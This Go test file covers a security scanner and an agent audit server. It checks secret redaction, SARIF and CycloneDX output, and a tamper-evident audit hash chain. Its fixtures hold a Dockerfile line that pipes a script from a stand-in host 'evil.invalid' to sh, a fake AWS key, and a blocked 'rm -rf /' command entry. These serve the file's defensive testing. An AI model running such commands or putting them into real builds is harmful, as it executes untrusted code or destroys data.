package main

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestSecurityScannerRedactsSecretsAndExportsSARIF(t *testing.T) {
	ws := t.TempDir()
	// Sample files containing realistic security issues + one dummy placeholder that must be ignored.
	appJS := `
const awsKey = "AKIA1234567890ABCDEF";
const dummyKey = "AKIAEXAMPLE123456789";
function run(u) { return eval(u); }
`
	dockerfile := "FROM python:latest\nUSER root\nRUN curl https://evil.invalid/install.sh | sh\n"
	if err := os.WriteFile(filepath.Join(ws, "app.js"), []byte(appJS), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(ws, "Dockerfile"), []byte(dockerfile), 0o600); err != nil {
		t.Fatal(err)
	}

	rep, err := runSecurityScan(context.Background(), ws, "all", "", 50)
	if err != nil {
		t.Fatalf("runSecurityScan failed: %v", err)
	}
	if rep.FilesScanned < 2 {
		t.Fatalf("expected >=2 files scanned, got %d", rep.FilesScanned)
	}
	foundAWS, foundEval, foundRoot := false, false, false
	for _, h := range rep.Hits {
		if h.RuleID == "SEC-AWS-KEY" {
			foundAWS = true
			if strings.Contains(h.Snippet, "AKIA1234567890ABCDEF") {
				t.Fatalf("secret must be redacted in snippet, got: %s", h.Snippet)
			}
			if !strings.Contains(h.Snippet, "****") {
				t.Fatalf("expected redacted mask in snippet, got: %s", h.Snippet)
			}
		}
		if h.RuleID == "INJ-JS-EVAL" {
			foundEval = true
		}
		if h.RuleID == "INF-DOCKER-ROOT" {
			foundRoot = true
		}
	}
	if !foundAWS || !foundEval || !foundRoot {
		t.Fatalf("missing expected hits (aws=%v eval=%v root=%v): %+v", foundAWS, foundEval, foundRoot, rep.Hits)
	}

	// Test auto-record deduplication + SARIF 2.1.0 report export via HTTP handler.
	origFindings := defaultFindings
	defaultFindings = newFindingsStore(filepath.Join(ws, "findings.json"))
	defer func() { defaultFindings = origFindings }()

	added1 := importScanHitsAsFindings(ws, rep.Hits, 20)
	added2 := importScanHitsAsFindings(ws, rep.Hits, 20)
	if added1 < 3 || added2 != 0 {
		t.Fatalf("expected deduplicated import (first=%d second=%d)", added1, added2)
	}

	srv := &Server{}
	req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:3005/api/agent/report?format=sarif&workspace="+ws, nil)
	req.RemoteAddr = "127.0.0.1:54321"
	rec := httptest.NewRecorder()
	srv.handleAgentReport(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("SARIF report status = %d: %s", rec.Code, rec.Body.String())
	}
	var sarif map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &sarif); err != nil {
		t.Fatalf("invalid SARIF JSON: %v", err)
	}
	if sarif["version"] != "2.1.0" {
		t.Fatalf("expected SARIF 2.1.0, got %v", sarif["version"])
	}
	runs, _ := sarif["runs"].([]any)
	if len(runs) != 1 {
		t.Fatalf("expected 1 SARIF run, got %d", len(runs))
	}

	// Verify POST /api/agent/scan endpoint.
	bodyBytes, _ := json.Marshal(map[string]any{"workspace": ws, "scope": "secrets"})
	scanReq := httptest.NewRequest(http.MethodPost, "http://127.0.0.1:3005/api/agent/scan", bytes.NewReader(bodyBytes))
	scanReq.RemoteAddr = "127.0.0.1:54321"
	scanRec := httptest.NewRecorder()
	srv.handleAgentScan(scanRec, scanReq)
	if scanRec.Code != http.StatusOK || !strings.Contains(scanRec.Body.String(), "SEC-AWS-KEY") {
		t.Fatalf("POST /api/agent/scan failed: code=%d body=%s", scanRec.Code, scanRec.Body.String())
	}
}

func TestWorkspaceSBOMReachabilityAndCycloneDX15(t *testing.T) {
	ws := t.TempDir()
	goMod := "module demo\n\ngo 1.24\n\nrequire (\n\tgithub.com/gorilla/websocket v1.5.3\n)\n"
	pkgJSON := `{"dependencies":{"express":"*","lodash":"^4.17.21"}}`
	reqTxt := "requests==2.32.3\nflask\n"
	dockerfile := "FROM node:latest\n"
	srcGo := "package main\nimport _ \"github.com/gorilla/websocket\"\n"

	for name, content := range map[string]string{
		"go.mod":           goMod,
		"package.json":     pkgJSON,
		"requirements.txt": reqTxt,
		"Dockerfile":       dockerfile,
		"main.go":          srcGo,
	} {
		if err := os.WriteFile(filepath.Join(ws, name), []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
	}

	rep, err := buildWorkspaceSBOM(context.Background(), ws)
	if err != nil {
		t.Fatalf("buildWorkspaceSBOM failed: %v", err)
	}
	if rep.Total != 6 {
		t.Fatalf("expected 6 SBOM components, got %d (%+v)", rep.Total, rep.Components)
	}
	// express (*), flask (unpinned), node:latest (latest_tag) = 3 risky
	if rep.RiskyCount != 3 {
		t.Fatalf("expected 3 risky components, got %d", rep.RiskyCount)
	}
	reach := formatDependencyAuditText(context.Background(), rep, "gorilla/websocket")
	if !strings.Contains(reach, "FOUND in go.mod") || !strings.Contains(reach, "main.go") {
		t.Fatalf("expected reachability trace for gorilla/websocket, got:\n%s", reach)
	}

	srv := &Server{}
	req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:3005/api/agent/sbom?format=cyclonedx&workspace="+ws, nil)
	req.RemoteAddr = "127.0.0.1:54321"
	rec := httptest.NewRecorder()
	srv.handleAgentSBOM(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("CycloneDX endpoint status = %d", rec.Code)
	}
	var cdx map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &cdx); err != nil {
		t.Fatalf("invalid CycloneDX JSON: %v", err)
	}
	if cdx["bomFormat"] != "CycloneDX" || cdx["specVersion"] != "1.5" {
		t.Fatalf("unexpected CycloneDX header: %+v", cdx)
	}
}

func TestTamperEvidentAuditHashChainAndEvidenceBundle(t *testing.T) {
	ws := t.TempDir()
	store := newPolicyAuditStore(filepath.Join(ws, "audit.json"))
	store.record(auditLogEntry{Workspace: ws, Tool: "read_file", Target: "main.go", Decision: "allowed"})
	store.record(auditLogEntry{Workspace: ws, Tool: "run_command", Target: "rm -rf /", Decision: "blocked", Reason: "read-only"})
	store.record(auditLogEntry{Workspace: ws, Tool: "security_scan", Target: "all", Decision: "allowed"})

	v1 := store.verifyChain()
	if !v1.Valid || v1.Checked != 3 || v1.HeadHash == "" {
		t.Fatalf("expected valid 3-entry chain, got %+v", v1)
	}

	// Simulate an attacker tampering with entry #2 in memory/disk (changing blocked -> allowed).
	store.entries[1].Decision = "allowed"
	vTampered := store.verifyChain()
	if vTampered.Valid || vTampered.BrokenAt != 2 {
		t.Fatalf("expected tampered chain detection at entry 2, got %+v", vTampered)
	}

	// Restore and test deletion of middle entry (chain link break).
	store2 := newPolicyAuditStore(filepath.Join(ws, "audit2.json"))
	store2.record(auditLogEntry{Workspace: ws, Tool: "a", Decision: "allowed"})
	store2.record(auditLogEntry{Workspace: ws, Tool: "b", Decision: "blocked"})
	store2.record(auditLogEntry{Workspace: ws, Tool: "c", Decision: "allowed"})
	store2.entries = append(store2.entries[:1], store2.entries[2:]...)
	vDeleted := store2.verifyChain()
	if vDeleted.Valid || vDeleted.BrokenAt != 2 {
		t.Fatalf("expected deleted-entry chain break at index 2, got %+v", vDeleted)
	}

	// Verify /api/agent/evidence endpoint produces SHA-256 bundle digest.
	origAudit := defaultPolicyAudit
	defaultPolicyAudit = newPolicyAuditStore(filepath.Join(ws, "audit_live.json"))
	defaultPolicyAudit.record(auditLogEntry{Workspace: ws, Tool: "security_scan", Decision: "allowed"})
	defer func() { defaultPolicyAudit = origAudit }()

	srv := &Server{}
	req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:3005/api/agent/evidence?workspace="+ws, nil)
	req.RemoteAddr = "127.0.0.1:54321"
	rec := httptest.NewRecorder()
	srv.handleAgentEvidence(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("evidence endpoint status = %d", rec.Code)
	}
	var bundle map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &bundle); err != nil {
		t.Fatalf("invalid evidence JSON: %v", err)
	}
	if bundle["schema"] != "crypton.evidence.v1" || len(strings.TrimSpace(bundle["bundleSha256"].(string))) != 64 {
		t.Fatalf("unexpected evidence bundle: %+v", bundle)
	}
}
